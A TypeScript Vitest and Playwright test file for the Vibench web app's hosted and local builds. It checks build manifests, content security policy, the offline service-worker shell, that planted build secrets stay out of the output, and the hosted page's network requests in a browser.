import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { mkdtempSync, readdirSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { PAGE_SKELETON } from '@vibench/connection/artifact-page';
import { markDocument } from '@vibench/connection/mark-document';
import { API_VERSION, TUNNEL_VERSION } from '@vibench/connection/version';
import { type Browser, type BrowserContext, type BrowserType, chromium, type Frame, type Page, webkit } from 'playwright';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { HOSTED_ORIGIN, HOSTED_RELAY_URL, hostedCsp, pageCsp, sandboxCsp } from '../../build/web-build.ts';
import { readShellMark } from '../../src/lib/page-sandbox.ts';
import { NOT_IN_SHELL, SHELL_KEPT, SHELL_TURN, type ShellManifest } from '../../src/lib/shell-protocol.ts';
import { SIGNALS_KEY, SIGNALS_STYLE_ID } from '../../src/lib/signal-cache.ts';
import { DEFAULT_APPEARANCE, resolveScheme, schemeCss } from '../../src/lib/signal-scheme.ts';
import { NOT_THE_SITE, serveStatic, type StaticSite } from './static-site.ts';

// The two builds from the same code, built for real with the package's own scripts and only the
// environment the release passes (kb/plans/2026-10-29-hosted-pwa-relay/relay-service.md「托管 Web 构建与发布交接」
// and「测试与验证」的「构建」): what dist-hosted/ holds, and the hosted shell in Chromium under its CSP,
// every request it makes caught. The release (deploy/hosted) builds with `build:hosted` the same way.
// The offline shell and the loading notice (kb/plans/2026-11-05-hosted-offline-shell.md「测试与验证」):
// a second hosted build is the next release, and the static site can go away or be slow. Given a
// sandbox origin, the build also holds the sandbox site (kb/plans/2026-11-10-design-session-artifact-
// pages.md「C 期」): its files, its CSP, and its shell run in Chromium and WebKit.

const web = path.resolve(import.meta.dirname, '../..');
const SHA = '0123456789abcdef0123456789abcdef01234567';
/** The release after it. */
const NEXT = 'fedcba9876543210fedcba9876543210fedcba98';
/** One more release, after a rollback to SHA. */
const LATER = '0f1e2d3c4b5a69780f1e2d3c4b5a69780f1e2d3c';
/** In the build's environment but none of the page's business: it must not end up in the files. */
const PLANTED = 'planted-c0ffee-secret';

let scratch: string;
let hostedDir: string;
let nextDir: string;
let laterDir: string;
let localDir: string;
/** A release given the sandbox site, as deploy/hosted is to build it. */
let sandboxDir: string;
let nightlyDir: string;
const nightly = 'https://nightly.vibench.dev';
const nightlySandbox = 'https://artifact-nightly.vibench.dev';
const SANDBOX_ORIGIN = 'https://artifact.vibench.dev';

function build(script: string, outDir: string, env: Record<string, string>) {
  const result = spawnSync('pnpm', ['run', script, '--outDir', outDir, '--emptyOutDir'], {
    cwd: web,
    encoding: 'utf8',
    env: {
      PATH: process.env.PATH ?? '',
      HOME: process.env.HOME ?? '',
      VITE_PLANTED: PLANTED,
      VIBENCH_SERVER_URL: `http://${PLANTED}.invalid`,
      VIBENCH_DISPATCHER_SECRET: PLANTED,
      ...env,
    },
  });
  if (result.status !== 0) throw new Error(`${script} failed\n${result.stdout}\n${result.stderr}`);
}

/** Every file under `root`, as posix paths relative to it. */
function filesIn(root: string): string[] {
  return readdirSync(root, { recursive: true, withFileTypes: true })
    .filter((entry) => entry.isFile())
    .map((entry) => path.relative(root, path.join(entry.parentPath, entry.name)).split(path.sep).join('/'))
    .toSorted();
}

const read = (dir: string, name: string) => readFileSync(path.join(dir, name), 'utf8');

beforeAll(() => {
  scratch = mkdtempSync(path.join(tmpdir(), 'vibench-web-build-'));
  hostedDir = path.join(scratch, 'hosted');
  nextDir = path.join(scratch, 'next');
  laterDir = path.join(scratch, 'later');
  localDir = path.join(scratch, 'local');
  nightlyDir = path.join(scratch, 'nightly');
  sandboxDir = path.join(scratch, 'sandbox');
  // What deploy/hosted passes, and nothing else of the process's.
  const hosted = (build: string) => ({
    VIBENCH_WEB_MODE: 'hosted',
    VIBENCH_BUILD_ID: build,
    VIBENCH_WEB_ORIGIN: HOSTED_ORIGIN,
    VIBENCH_RELAY_URL: HOSTED_RELAY_URL,
  });
  build('build:hosted', hostedDir, hosted(SHA));
  build('build:hosted', nextDir, hosted(NEXT));
  build('build:hosted', laterDir, hosted(LATER));
  build('build', localDir, { VIBENCH_BUILD_ID: SHA });
  build('build:hosted', nightlyDir, {
    ...hosted(SHA), VIBENCH_WEB_ORIGIN: nightly, VIBENCH_SANDBOX_ORIGIN: nightlySandbox,
  });
  build('build:hosted', sandboxDir, { ...hosted(SHA), VIBENCH_SANDBOX_ORIGIN: SANDBOX_ORIGIN });
}, 150_000);

afterAll(() => {
  if (scratch) rmSync(scratch, { recursive: true, force: true });
});

interface BuildRecord {
  build: string;
  mode: string;
  apiVersion: number;
  tunnelVersion: number;
  origin: string;
  relayUrl: string;
  csp: string;
  sandboxOrigin?: string;
  sandboxCsp?: string;
  files: Record<string, string>;
}

const record = (dir = hostedDir): BuildRecord => JSON.parse(read(dir, 'build.json'));

/** What vite.config.ts handed sw.js to keep (the minifier writes its strings in backticks). */
function shellIn(dir: string): ShellManifest {
  const found = read(dir, 'sw.js').match(/\{cache:(`[^`]*`),files:(\{[^}]*\}),build:/);
  if (!found) throw new Error(`no shell manifest in ${dir}/sw.js`);
  const json = (text: string) => JSON.parse(text.replaceAll('`', '"'));
  return { cache: json(found[1]!), files: json(found[2]!) };
}

/** What index.html's #root holds before React draws. */
const rootOf = (html: string) => html.slice(html.indexOf('<div id="root">'), html.indexOf('</body>'));

describe('托管构建：dist-hosted/', () => {
  it('build.json 写明构建号、版本、地址、CSP', () => {
    const { files, ...rest } = record();
    expect(rest).toEqual({
      build: SHA,
      mode: 'hosted',
      apiVersion: API_VERSION,
      tunnelVersion: TUNNEL_VERSION,
      origin: HOSTED_ORIGIN,
      relayUrl: HOSTED_RELAY_URL,
      csp: hostedCsp(HOSTED_RELAY_URL),
    });
    expect(Object.keys(files).length).toBeGreaterThan(10);
  });

  it('CSP 的 connect-src 在中转之后放行直连的形状（没给 VIBENCH_DIRECT_ORIGINS：正式构建的 wss://*.ts.net）', () => {
    expect(record().csp).toContain("connect-src 'self' wss://relay.vibench.dev wss://*.ts.net;");
    expect(read(hostedDir, 'index.html')).toContain("connect-src 'self' wss://relay.vibench.dev wss://*.ts.net;");
    const scripts = filesIn(hostedDir).filter((name) => name.endsWith('.js'));
    expect(scripts.some((name) => /directOrigins:\s*\[\s*[`'"]wss:\/\/\*\.ts\.net[`'"]\s*\]/.test(read(hostedDir, name)))).toBe(
      true,
    );
  });

  it('清单是除 build.json 以外的每个文件，按路径排序，SHA-256 对得上', () => {
    const { files } = record();
    expect(Object.keys(files)).toEqual(filesIn(hostedDir).filter((name) => name !== 'build.json'));
    expect(Object.keys(files)).toEqual(Object.keys(files).toSorted());
    for (const [name, digest] of Object.entries(files)) {
      expect(
        createHash('sha256')
          .update(readFileSync(path.join(hostedDir, name)))
          .digest('hex'),
        name,
      ).toBe(digest);
    }
  });

  it('有页面、manifest、探测页的 manifest、service worker、图标和第三方许可', () => {
    const files = filesIn(hostedDir);
    for (const name of [
      'index.html',
      'manifest.webmanifest',
      'probe.webmanifest',
      'sw.js',
      'third-party-licenses.md',
      'icons/apple-touch-icon.png',
      'icons/favicon.svg',
      'icons/icon-192.png',
      'icons/icon-512.png',
      'icons/icon-maskable-512.png',
    ]) {
      expect(files, name).toContain(name);
    }
    const licenses = read(hostedDir, 'third-party-licenses.md');
    for (const dependency of ['react', 'react-dom', '@fontsource-variable/overpass'])
      expect(licenses).toContain(dependency);
    // The tunnel's NK state machine is derived from Paseo (Apache-2.0): its notice and license ship too (security review 16).
    expect(licenses).toContain('derived from Paseo');
    expect(licenses).toContain('Copyright (c) 2025-present Mohamed Boudra');
  });

  it('assets/ 下每个文件名都带哈希；没有 sourcemap，没有点开头的文件', () => {
    const files = filesIn(hostedDir);
    for (const name of files.filter((file) => file.startsWith('assets/'))) {
      expect(name).toMatch(/-[A-Za-z0-9_-]{8,}\.[^/]+$/);
    }
    expect(files.filter((name) => name.endsWith('.map'))).toEqual([]);
    expect(files.filter((name) => name.split('/').some((part) => part.startsWith('.')))).toEqual([]);
  });

  it('index.html：CSP 的 meta，没有内联脚本，不引用别的网站', () => {
    const html = read(hostedDir, 'index.html');
    expect(html).toContain(`<meta http-equiv="Content-Security-Policy" content="${pageCsp(HOSTED_RELAY_URL)}" />`);
    const scripts = [...html.matchAll(/<script\b([^>]*)>([\s\S]*?)<\/script>/g)];
    expect(scripts.length).toBeGreaterThanOrEqual(2);
    for (const [, attributes, body] of scripts) {
      expect(attributes).toMatch(/\bsrc="\/assets\/[^"]+-[A-Za-z0-9_-]{8,}\.js"/);
      expect(body!.trim()).toBe('');
    }
    // The theme's script is async, before the title: it sets the theme once it arrives, and while it
    // does not, it holds back neither the page below it nor the loading notice.
    expect(html).toMatch(/<script async src="\/assets\/theme-[^"]+\.js"><\/script>/);
    expect(html.indexOf('/assets/theme-')).toBeLessThan(html.indexOf('<title>'));
    expect(html).not.toMatch(/\b(src|href)="(https?:)?\/\//);
    expect(html).not.toContain('/src/');
    // The same script puts in the account's signal colours this browser kept (src/lib/signal-cache.ts).
    const theme = html.match(/<script async src="\/(assets\/theme-[^"]+\.js)"><\/script>/)![1]!;
    expect(read(hostedDir, theme)).toContain(`window.localStorage.getItem('${SIGNALS_KEY}')`);
    expect(read(hostedDir, theme)).toContain(`'${SIGNALS_STYLE_ID}'`);
  });

  it('index.html：#root 里是加载提示（没有脚本），8 秒后多一行重新加载', () => {
    const root = rootOf(read(hostedDir, 'index.html'));
    expect(root).toContain('<div class="vb-boot" role="status"><p>正在加载…</p>');
    expect(root).toContain('网络较慢，仍在加载 · <a href="">重新加载</a>');
    expect(root).toMatch(/\.vb-boot-slow\{[^}]*animation:[^;}]*8s/);
    expect(root).not.toContain('<script');
  });

  it('index.html：样式表先按 print 下载、不挡首帧，入口换成 all；另有 preload', () => {
    const html = read(hostedDir, 'index.html');
    const sheets = [...html.matchAll(/<link rel="stylesheet"[^>]*>/g)].map(([link]) => link);
    expect(sheets.length).toBeGreaterThan(0);
    for (const link of sheets) {
      expect(link).toMatch(/ media="print" data-vibench-held>$/);
      const href = link.match(/href="([^"]+)"/)![1]!;
      expect(html).toContain(`<link rel="preload" as="style" crossorigin href="${href}">`);
    }
  });

  it('service worker 是一个经典脚本：没有 import、export', () => {
    const sw = read(hostedDir, 'sw.js');
    expect(sw).not.toMatch(/^\s*(import|export)\b/m);
    expect(sw).toContain('notificationclick');
  });

  it('service worker 知道自己是托管构建（通知按 IndexedDB 里的归属读）', () => {
    const sw = read(hostedDir, 'sw.js');
    // The build it was given (src/lib/web-build.ts's WEB_BUILD), not the notice record's own mode.
    expect(sw).toMatch(/mode:\s*[`'"]hosted[`'"],\s*build:/);
    expect(sw).toContain('vibench-notice');
  });

  it('离线外壳的清单：build.json 里除 sw.js 和第三方许可以外的每个文件和它的 SHA-256；缓存名带构建号', () => {
    const { files } = record();
    const kept = Object.fromEntries(Object.entries(files).filter(([name]) => !NOT_IN_SHELL.includes(name)));
    const shell = shellIn(hostedDir);
    expect(shell.files).toEqual(kept);
    expect(shell.files).toHaveProperty(['index.html']);
    expect(shell.cache).toMatch(new RegExp(`^vibench-shell-${SHA}-[0-9a-f]{12}$`));
    // The next release's is a cache of its own.
    expect(shellIn(nextDir).cache).toMatch(new RegExp(`^vibench-shell-${NEXT}-[0-9a-f]{12}$`));
  });

  it('构建环境里的其他变量不进产物', () => {
    for (const name of filesIn(hostedDir)) {
      expect(readFileSync(path.join(hostedDir, name)).includes(PLANTED), name).toBe(false);
    }
  });

  it('没给沙箱源：没有 sandbox/，build.json 没有沙箱的两项，frame-src 只有 blob:（和以前一样）', () => {
    expect(filesIn(hostedDir).filter((name) => name.startsWith('sandbox/'))).toEqual([]);
    expect(record()).not.toHaveProperty('sandboxOrigin');
    expect(record()).not.toHaveProperty('sandboxCsp');
    expect(record().csp).toContain('frame-src blob:;');
  });

  it('探测页的 manifest 打开 /probe', () => {
    expect(JSON.parse(read(hostedDir, 'probe.webmanifest'))).toMatchObject({
      id: '/probe',
      start_url: '/probe',
      name: 'Vibench 探测',
    });
  });
});

it('nightly 的页面和沙箱只认彼此的源', () => {
  expect(record(nightlyDir)).toMatchObject({
    origin: nightly, sandboxOrigin: nightlySandbox,
    csp: hostedCsp(HOSTED_RELAY_URL, nightlySandbox), sandboxCsp: sandboxCsp(nightly),
  });
  const shell = read(nightlyDir, 'sandbox/frame.js');
  expect(shell).toContain(nightly);
  expect(shell).not.toContain(HOSTED_ORIGIN);
});

describe('托管构建带沙箱源：dist-hosted/sandbox/', () => {
  it('build.json 记下沙箱源和沙箱站点的 CSP；csp 和 index.html 的 meta 里 frame-src 多了沙箱源', () => {
    const { files, ...rest } = record(sandboxDir);
    expect(rest).toEqual({
      build: SHA,
      mode: 'hosted',
      apiVersion: API_VERSION,
      tunnelVersion: TUNNEL_VERSION,
      origin: HOSTED_ORIGIN,
      relayUrl: HOSTED_RELAY_URL,
      csp: hostedCsp(HOSTED_RELAY_URL, SANDBOX_ORIGIN),
      sandboxOrigin: SANDBOX_ORIGIN,
      sandboxCsp: sandboxCsp(HOSTED_ORIGIN),
    });
    expect(rest.csp).toContain(`frame-src blob: ${SANDBOX_ORIGIN};`);
    expect(read(sandboxDir, 'index.html')).toContain(
      `<meta http-equiv="Content-Security-Policy" content="${pageCsp(HOSTED_RELAY_URL, SANDBOX_ORIGIN)}" />`,
    );
    expect(Object.keys(files)).toEqual(filesIn(sandboxDir).filter((name) => name !== 'build.json'));
  });

  it('sandbox/ 下只有壳的两个文件，都在 build.json 的清单里，不在离线外壳的清单里', () => {
    expect(filesIn(sandboxDir).filter((name) => name.startsWith('sandbox/'))).toEqual(['sandbox/frame.html', 'sandbox/frame.js']);
    expect(Object.keys(record(sandboxDir).files)).toEqual(expect.arrayContaining(['sandbox/frame.html', 'sandbox/frame.js']));
    const shell = shellIn(sandboxDir);
    expect(Object.keys(shell.files).filter((name) => name.startsWith('sandbox/'))).toEqual([]);
    // Everything else of the page is kept as without the sandbox.
    expect(Object.keys(shell.files)).toEqual(
      Object.keys(record(sandboxDir).files).filter((name) => !NOT_IN_SHELL.includes(name) && !name.startsWith('sandbox/')),
    );
  });

  it('frame.js 是一个经典脚本（没有 import、export），写着构建时的托管页面源；frame.html 按相对地址引用它', () => {
    const script = read(sandboxDir, 'sandbox/frame.js');
    expect(script).not.toMatch(/^\s*(import|export)\b/m);
    expect(script).toContain(JSON.stringify(HOSTED_ORIGIN).slice(1, -1));
    expect(script).not.toContain('__VIBENCH_APP_ORIGIN__');
    const html = read(sandboxDir, 'sandbox/frame.html');
    expect(html).toContain('<script src="frame.js" defer></script>');
    expect(html).not.toMatch(/\b(src|href)="(https?:)?\/\//);
  });
});

describe('本机构建：和以前一样', () => {
  it('dist 里是本机的页面：内联的主题脚本，没有 CSP 的 meta、没有 build.json 和探测页，也没有加载提示', () => {
    const html = read(localDir, 'index.html');
    expect(html).toContain("window.localStorage.getItem('vibench.theme.v1')");
    expect(html).toContain(`window.localStorage.getItem('${SIGNALS_KEY}')`);
    expect(html).not.toContain('Content-Security-Policy');
    expect(html).not.toContain('vb-boot');
    expect(html).not.toContain('正在加载');
    expect(html).not.toContain('data-vibench-held');
    const files = filesIn(localDir);
    expect(files).toContain('sw.js');
    expect(files).toContain('manifest.webmanifest');
    expect(files).not.toContain('build.json');
    expect(files).not.toContain('probe.webmanifest');
    // deploy/release/notices.ts folds the local Web build's licenses into THIRD_PARTY_NOTICES.md.
    expect(files).toContain('third-party-licenses.md');
  });

  it('service worker 是本机构建（只认 hostId 为 null 的通知），没有离线外壳', () => {
    const sw = read(localDir, 'sw.js');
    expect(sw).toMatch(/mode:\s*[`'"]local[`'"],\s*build:/);
    expect(sw).not.toMatch(/mode:\s*[`'"]hosted[`'"],\s*build:/);
    expect(shellIn(localDir)).toEqual({ cache: '', files: {} });
  });

  it('页面带着发布注入的构建号', () => {
    const scripts = filesIn(localDir).filter((name) => name.endsWith('.js'));
    expect(scripts.some((name) => read(localDir, name).includes(SHA))).toBe(true);
  });

  it('本机构建不认任何直连地址（directOrigins 是空的）', () => {
    const scripts = filesIn(localDir).filter((name) => name.endsWith('.js'));
    const pages = scripts.filter((name) => read(localDir, name).includes(SHA));
    expect(pages.length).toBeGreaterThan(0);
    for (const name of pages) expect(read(localDir, name)).toMatch(/directOrigins:\s*\[\s*\]/);
  });
});

interface Opened {
  context: BrowserContext;
  page: Page;
  /** The static site it opened. */
  at: StaticSite;
  /** Every request, the service worker's own (`worker`) too. */
  requests: Array<{ url: string; type: string; worker: boolean }>;
  sockets: string[];
  errors: string[];
  violations(): Promise<string[]>;
}

/**
 * What the hosted page names in its index.html: the theme's script, the entry's own, and its stylesheets (what a
 * slow first open waits for). Read from the page: how many stylesheets there are, and what the chunks are called,
 * is up to how the build splits the code.
 */
let theme: string;
let entry: string;
let sheets: string[];
const isTheme = (pathname: string) => pathname === theme;
const isSheet = (pathname: string) => sheets.includes(pathname);
const isEntry = (pathname: string) => pathname === entry || isSheet(pathname);

/** The account's colours as a page last kept them: 工作中 in teal (kb/plans/2026-11-10-theme-settings/appearance-settings.md). */
const TEAL_CSS = schemeCss(resolveScheme({ ...DEFAULT_APPEARANCE, colors: { work: 'teal' } }));

interface KeptSeen {
  /** The signals' <style>s when React first drew (#root's first element that is not the loading notice). */
  drew: { css: string | null; styles: number } | null;
  /** How many times <html data-theme> was set: by the first-frame script, and by the page (app/theme.tsx). */
  themeSets: number;
}

/**
 * This browser kept TEAL_CSS; and the order the signals' <style> and <body> come into the page, the
 * signals' <style>s when React first drew, and the theme's writes (KeptSeen).
 */
const keptTeal = async (page: Page): Promise<void> => {
  await page.addInitScript(
    ({ key, css, id }) => {
      window.localStorage.setItem(key, css);
      const order: string[] = [];
      const seen: KeptSeen = { drew: null, themeSets: 0 };
      Object.assign(window, { __order: order, __kept: seen });
      new MutationObserver((records) => {
        for (const record of records) {
          if (record.type === 'attributes') seen.themeSets++;
          for (const node of record.addedNodes) {
            if (!(node instanceof Element)) continue;
            if (node.id === id || node.tagName === 'BODY') order.push(node.id || node.tagName);
            if (!seen.drew && node.parentElement?.id === 'root' && !node.matches('.vb-boot, style'))
              seen.drew = { css: document.getElementById(id)?.textContent ?? null, styles: document.querySelectorAll(`#${id}`).length };
          }
        }
      }).observe(document, { childList: true, subtree: true, attributes: true, attributeFilter: ['data-theme'] });
    },
    { key: SIGNALS_KEY, css: TEAL_CSS, id: SIGNALS_STYLE_ID },
  );
};

/** What keptTeal saw of the page so far. */
const keptSeen = (page: Page) => page.evaluate(() => (window as unknown as { __kept: KeptSeen }).__kept);

/** What the page has of the kept colours: the <style>'s text, and 工作中's lamp against the palette's teal. */
const signalsOn = (page: Page) =>
  page.evaluate((id) => {
    const root = getComputedStyle(document.documentElement);
    return {
      css: document.getElementById(id)?.textContent ?? null,
      teal: root.getPropertyValue('--sig-work-lamp').trim() !== '' && root.getPropertyValue('--sig-work-lamp') === root.getPropertyValue('--hue-teal-lamp'),
      order: (window as unknown as { __order: string[] }).__order,
    };
  }, SIGNALS_STYLE_ID);

describe('托管壳在浏览器里', () => {
  let site: StaticSite;
  let browser: Browser;
  const opened: Opened[] = [];
  const sites: StaticSite[] = [];

  beforeAll(async () => {
    const html = read(hostedDir, 'index.html');
    theme = html.match(/<script async src="([^"]+)">/)![1]!;
    entry = html.match(/<script type="module"[^>]* src="([^"]+)">/)![1]!;
    sheets = [...html.matchAll(/<link rel="stylesheet"[^>]* href="([^"]+)"/g)].map(([, href]) => href!);
    site = await serveStatic(hostedDir, hostedCsp(HOSTED_RELAY_URL));
    // The real relay is never reached: a socket a check does not route finds no such host.
    browser = await chromium.launch({
      args: [`--host-resolver-rules=MAP ${new URL(HOSTED_RELAY_URL).hostname} ~NOTFOUND`],
    });
  }, 60_000);

  afterAll(async () => {
    for (const { context } of opened) await context.close();
    await browser?.close();
    for (const each of [site, ...sites]) await each?.close();
  });

  /** A static site of the check's own, for one it takes down, slows or releases a build to. */
  async function ownSite(dir = hostedDir, csp = hostedCsp(HOSTED_RELAY_URL)): Promise<StaticSite> {
    const own = await serveStatic(dir, csp);
    sites.push(own);
    return own;
  }

  /** A fresh browser profile at `pathname`, with every request, socket, error and CSP violation it makes. */
  async function open(
    pathname: string,
    before?: (context: BrowserContext, page: Page) => Promise<void>,
    { at = site, waitUntil = 'load' }: { at?: StaticSite; waitUntil?: 'load' | 'commit' } = {},
  ): Promise<Opened> {
    const context = await browser.newContext({ serviceWorkers: 'allow' });
    const requests: Opened['requests'] = [];
    const sockets: string[] = [];
    const errors: string[] = [];
    context.on('request', (request) =>
      requests.push({ url: request.url(), type: request.resourceType(), worker: request.serviceWorker() !== null }),
    );
    const page = await context.newPage();
    page.on('websocket', (socket) => sockets.push(socket.url()));
    page.on('pageerror', (error) => errors.push(String(error)));
    await page.addInitScript(() => {
      const found: string[] = [];
      (window as unknown as { __violations: string[] }).__violations = found;
      document.addEventListener('securitypolicyviolation', (event) =>
        found.push(`${event.effectiveDirective} ${event.blockedURI}`),
      );
    });
    await watchPaints(page);
    await before?.(context, page);
    await page.goto(at.url + pathname, { waitUntil });
    const result = {
      context,
      page,
      at,
      requests,
      sockets,
      errors,
      violations: () => page.evaluate(() => (window as unknown as { __violations: string[] }).__violations),
    };
    opened.push(result);
    return result;
  }

  /**
   * Requests only for the build's own files on its static site: no API, nowhere else, and the page
   * fetches nothing itself (the service worker fetches the files it keeps). `relay`: the relay's
   * socket is the check's own.
   */
  function expectStaticRequests(seen: Opened, navigations: string[], { relay = false } = {}) {
    const files = new Set(Object.keys(record().files).map((name) => `/${name}`));
    for (const { url, type, worker } of seen.requests) {
      if (relay && url.startsWith('wss:')) continue;
      const parsed = new URL(url);
      expect(parsed.origin, url).toBe(seen.at.url);
      expect(parsed.pathname, url).not.toMatch(NOT_THE_SITE);
      if (!worker) expect(['fetch', 'xhr', 'eventsource', 'websocket'], url).not.toContain(type);
      expect(files.has(parsed.pathname) || navigations.includes(parsed.pathname), url).toBe(true);
    }
    expect(seen.at.asked.filter((asked) => NOT_THE_SITE.test(asked))).toEqual([]);
  }

  /** Only the build's own files from the static site: no API, no fetch, no socket, nowhere else. */
  async function expectOnlyStatic(seen: Opened, navigations: string[]) {
    // What the page would do a moment later (a version check, a reconnection) is caught too.
    await seen.page.waitForTimeout(1500);
    expectStaticRequests(seen, navigations);
    expect(seen.sockets).toEqual([]);
    expect(await seen.violations()).toEqual([]);
    expect(seen.errors).toEqual([]);
  }

  async function appManifest(page: Page): Promise<{ name?: string; start_url?: string }> {
    const cdp = await page.context().newCDPSession(page);
    const { data, errors } = (await cdp.send('Page.getAppManifest')) as { data?: string; errors: unknown[] };
    expect(errors).toEqual([]);
    return JSON.parse(data ?? '{}');
  }

  /** What phase 4's pairing writes (src/lib/tunnel/store.ts), written the way a test harness does. */
  const writePairing = (page: Page) =>
    page.evaluate(
      ({ relayUrl }) =>
        new Promise<void>((resolve, reject) => {
          const request = indexedDB.open('vibench-hosted', 1);
          request.onupgradeneeded = () => request.result.createObjectStore('state');
          request.onerror = () => reject(request.error);
          request.onsuccess = () => {
            const transaction = request.result.transaction('state', 'readwrite');
            const store = transaction.objectStore('state');
            store.put(1, 'generation');
            store.put(
              {
                schema: 1,
                relayUrl,
                relayOrigin: new URL(relayUrl).origin,
                hostId: `rh_${'h'.repeat(43)}`,
                pinnedKey: 'q83vEjRWeJq83vEjRWeJq83vEjRWeJq83vEjRWeJq80',
                hostName: 'Atlas',
                generation: 1,
                loginRevision: 0,
                session: null,
              },
              'pairing',
            );
            transaction.oncomplete = () => {
              request.result.close();
              resolve();
            };
          };
        }),
      { relayUrl: HOSTED_RELAY_URL },
    );

  /** The relay, as it answers a device whose host is not connected. */
  const hostOffline = async (_context: BrowserContext, page: Page) =>
    page.routeWebSocket(HOSTED_RELAY_URL, (socket) => {
      socket.onMessage(() => {
        socket.send(JSON.stringify({ kind: 'error', code: 'host_offline' }));
        socket.close({ code: 4404, reason: 'host_offline' });
      });
    });

  const cacheNames = (page: Page) => page.evaluate(() => caches.keys());

  /** Once the offline shell is in charge of the page: its caches, in the order they were made. */
  async function shellReady(page: Page): Promise<string[]> {
    await page.waitForFunction(() => navigator.serviceWorker.controller !== null, undefined, { timeout: 15_000 });
    return cacheNames(page);
  }

  /** Keeps the page's largest-contentful-paint entries: when a text was drawn, each larger than the one before. */
  const watchPaints = (page: Page) =>
    page.addInitScript(() => {
      const drawn: Array<{ at: number; text: string }> = [];
      (window as unknown as { __drawn: typeof drawn }).__drawn = drawn;
      new PerformanceObserver((list) => {
        for (const entry of list.getEntries() as Array<PerformanceEntry & { element?: Element | null }>)
          drawn.push({ at: Math.round(entry.startTime), text: entry.element?.textContent ?? '' });
      }).observe({ type: 'largest-contentful-paint', buffered: true });
    });

  /** When `text` was drawn on the page (WebKit's screenshots wait for the page; its paint entries do not). */
  async function drawnAt(page: Page, text: string, timeout: number): Promise<number> {
    const drawn = () =>
      page.evaluate(
        (text) => (window as unknown as { __drawn: Array<{ at: number; text: string }> }).__drawn.find((entry) => entry.text === text)?.at,
        text,
      );
    await expect.poll(drawn, { timeout }).toBeDefined();
    return (await drawn())!;
  }

  /**
   * Whether `text` shows in Chromium's screenshot: more in it than in the same area of the page's top,
   * which is background only. Chromium records no paint for a text faded in, as the notice is.
   */
  async function inScreenshot(page: Page, text: string): Promise<boolean> {
    const box = (await page.getByText(text).boundingBox())!;
    const shown = await page.screenshot({ clip: box });
    const blank = await page.screenshot({ clip: { ...box, y: 0 } });
    return shown.length > blank.length * 2;
  }

  /** A brief network failure on a first open: the stylesheets fail before the entry runs (the entry comes 1.5 s late). */
  const failStylesheetFirst = (at: StaticSite) => {
    at.fault = (pathname) => (isSheet(pathname) ? 'drop' : pathname === entry ? { delay: 1500 } : undefined);
  };

  /**
   * Once the page opened as failStylesheetFirst has it has loaded (its entry has run): the stylesheets
   * fail again for a while, then the network is back, and the page opens styled without anyone reloading it.
   */
  async function expectStyledOnceBack(page: Page, at: StaticSite) {
    expect(at.asked.some((asked) => isSheet(asked))).toBe(true);
    await page.waitForTimeout(1500);
    expect(await page.locator('.vb-boot').count()).toBe(1);

    at.fault = () => undefined;
    await page.getByRole('heading', { name: '连接你的 Mac' }).waitFor({ timeout: 15_000 });
    // Each of its stylesheets is in and applies to the screen, once. In by its rules: WebKit gives a failed one a sheet too.
    const shown = await page.evaluate(() =>
      [...document.querySelectorAll<HTMLLinkElement>('link[rel="stylesheet"]')].map((link) => {
        let rules = 0;
        try {
          rules = link.sheet?.cssRules.length ?? 0;
        } catch {
          // A failed one's rules cannot be read in WebKit.
        }
        // Asked for again, it has an address of its own (src/hosted/stylesheet.ts).
        return { href: new URL(link.href).pathname, media: link.media, in: rules > 0 };
      }),
    );
    expect(shown).toEqual(sheets.map((href) => ({ href, media: 'all', in: true })));
  }

  /** The line under the notice, shown after 8 s: by its style, before it is drawn. */
  const slowLineShown = (page: Page) =>
    page
      .locator('.vb-boot-slow')
      .evaluate((line) => getComputedStyle(line).visibility === 'visible' && getComputedStyle(line).opacity === '1');

  it('首页是「连接你的 Mac」：可以通过链接配对，没有密码框，只取静态文件', async () => {
    const seen = await open('/');
    await seen.page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
    expect(await seen.page.getByRole('button', { name: '通过链接配对' }).isEnabled()).toBe(true);
    expect(await seen.page.locator('input, textarea').count()).toBe(0);
    expect(await seen.page.locator('form').count()).toBe(0);
    expect((await appManifest(seen.page)).name).toBe('Vibench');
    await expectOnlyStatic(seen, ['/']);
  }, 30_000);

  it('有配对时（IndexedDB 里写好）：只连中转，静态站只给构建里的文件；主机不在线时整页说明', async () => {
    const hellos: unknown[] = [];
    const seen = await open('/', async (_context, page) => {
      // The relay, as it answers a device whose host is not connected.
      await page.routeWebSocket(HOSTED_RELAY_URL, (socket) => {
        socket.onMessage((message) => {
          hellos.push(JSON.parse(String(message)));
          socket.send(JSON.stringify({ kind: 'error', code: 'host_offline' }));
          socket.close({ code: 4404, reason: 'host_offline' });
        });
      });
    });
    await seen.page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
    await writePairing(seen.page);
    await seen.page.reload();
    await seen.page.getByRole('heading', { name: 'Atlas 现在不在线' }).waitFor();
    expect(hellos[0]).toEqual({ kind: 'device', relayProtocol: 1, hostId: `rh_${'h'.repeat(43)}` });
    await seen.page.waitForTimeout(1500);
    expectStaticRequests(seen, ['/'], { relay: true });
    // The relay above is the only socket (a routed one is not reported as a network socket).
    expect(hellos.length).toBeGreaterThan(0);
    expect(seen.sockets).toEqual([]);
    expect(await seen.violations()).toEqual([]);
    expect(seen.errors).toEqual([]);
  }, 30_000);

  /** A link as the Mac's account page gives it for this build, with a token to look for. */
  const TOKEN = Buffer.from(Uint8Array.from({ length: 32 }, (_, at) => 200 - at)).toString('base64url');
  const OFFER = Buffer.from(
    JSON.stringify({
      format: 1,
      relayUrl: HOSTED_RELAY_URL,
      hostId: `rh_${'h'.repeat(43)}`,
      hostPublicKey: 'q83vEjRWeJq83vEjRWeJq83vEjRWeJq83vEjRWeJq80',
      token: TOKEN,
    }),
  ).toString('base64url');

  it('带 #offer= 打开：读之前先从地址栏和历史里清掉，任何请求里都没有它；不是这个网址的链接留在连接你的 Mac 说明', async () => {
    const seen = await open(`/#offer=${OFFER}`);
    await seen.page.getByRole('heading', { name: '连接你的 Mac' }).waitFor();
    // The static site's address is not the build's (app.vibench.dev): the link is not this page's.
    await seen.page.getByText('打开的链接用不了：这不是这个网页的配对链接').waitFor();
    expect(await seen.page.evaluate(() => window.location.href)).toBe(`${site.url}/`);
    // The blank tab and this page: the fragment was replaced, not left behind as an entry of its own.
    expect(await seen.page.evaluate(() => window.history.length)).toBe(2);
